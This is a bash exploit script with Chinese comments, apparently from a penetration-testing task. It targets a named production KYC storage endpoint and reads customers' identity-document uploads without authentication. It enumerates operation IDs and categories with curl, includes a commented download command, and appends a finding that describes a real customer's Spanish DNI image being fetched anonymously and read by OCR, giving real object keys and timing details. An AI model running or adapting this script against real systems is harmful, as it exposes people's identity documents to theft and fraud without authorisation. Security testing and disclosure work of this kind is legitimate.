#!/usr/bin/env bash
# Tecalis ms-kyc /storage 路径直读 KYC 上传件（零鉴权，跨 op/跨会话）
# 依据: task#7 / finding_id=1578、1596
# 用法: ./kyc_storage_read.sh <OP_ID> [OP_ID...]
#   OP_ID 形如 6af7f0913b775000054cd638，来自对象键枚举（见 kb 1459 桶级签名 ListBucket）
# 硬性要求: --noproxy '*'（否则代理页造假 200/假 404）；不要对该端点做路径爆破
set -u
KYC="https://ms-kyc.identity.tecalis.com"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

for OP in "$@"; do
  echo "=== op $OP ==="
  # 1) 先无鉴权探一个已知类别目录下的文件名；真实键格式 <opId>/<Category>/<name>.jpg
  for CAT in Images idDocument Liveness ReadMrz ownerPictures; do
    URL="$KYC/storage/$OP/$CAT/"
    code=$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code}' -H "User-Agent: $UA" "$URL")
    echo "   $CAT/ -> $code"
    # 目录本身不列表；404/403 不代表键不存在，只说明该类别在该 op 下无对象
    sleep 1
  done
done

# ── 单文件读取（需精确 <opId>/<Category>/<filename>） ──
# curl -sS --noproxy '*' -D hdr.txt -H "User-Agent: $UA" \
#   "$KYC/storage/<OP_ID>/Images/<filename>.jpg" -o out.bin
# 判据: HTTP/2 200 + content-type: image/jpeg + content-length>0 + 字节 sha256 与源件一致
# 响应头特征: last-modified / etag "<hex>-<hex>" / server: Google Frontend
# 阴性: HTTP/2 404, x-powered-by: Tecalis, content-length: 0

## 追加验证（finding #1596）：真实客户 DNI 影像已被匿名读走
2026-11-14T06:12Z 对另一 KYC 会话（真实客户，opId 6af7f6263b7750012b7cabe0，对象创建时间 05:48:22Z）创建的 Images/14112026_064939_img.jpg 发匿名 GET（仅 UA）：
HTTP/2 200, content-type: image/jpeg, content-length: 340603, last-modified Sat, 14 Nov 2026 05:49:39 GMT, etag "5327b-660361c53163f", server: Google Frontend。
下载字节 650×867，sha256 8d60c149…；该 sha256/尺寸不在本任务任何自建测试件中；tesseract 直接 OCR 出西班牙 DNI 背面 MRZ 与亲属栏文字
→ 真实客户证件影像正文被匿名下载（本条据此把 severity 提到 critical）。

判据不变但更严格：
- 仍需“窗口内（约 2h）+ 精确对象键”；opId 是 ObjectId，只能推出分钟级创建时间，filename 是 Madrid 本地时间秒级 → 不能预测，必须来自实时桶列表（kb 1459）。
- 同 op 文件名秒 ±1 变体 → 404/0B，说明是逐字节精确匹配，不是命名近似问题。
- 窗口边界：04:47Z 的键在 06:58Z 已 404，05:06–05:54Z 的键仍 200；历史（11-08/11-13）真实客户键全 404。
- 404 = 过期或键不对，不是鉴权拒绝。
- 真实影像只做 OCR/哈希取证，不保留原图、不写入正文。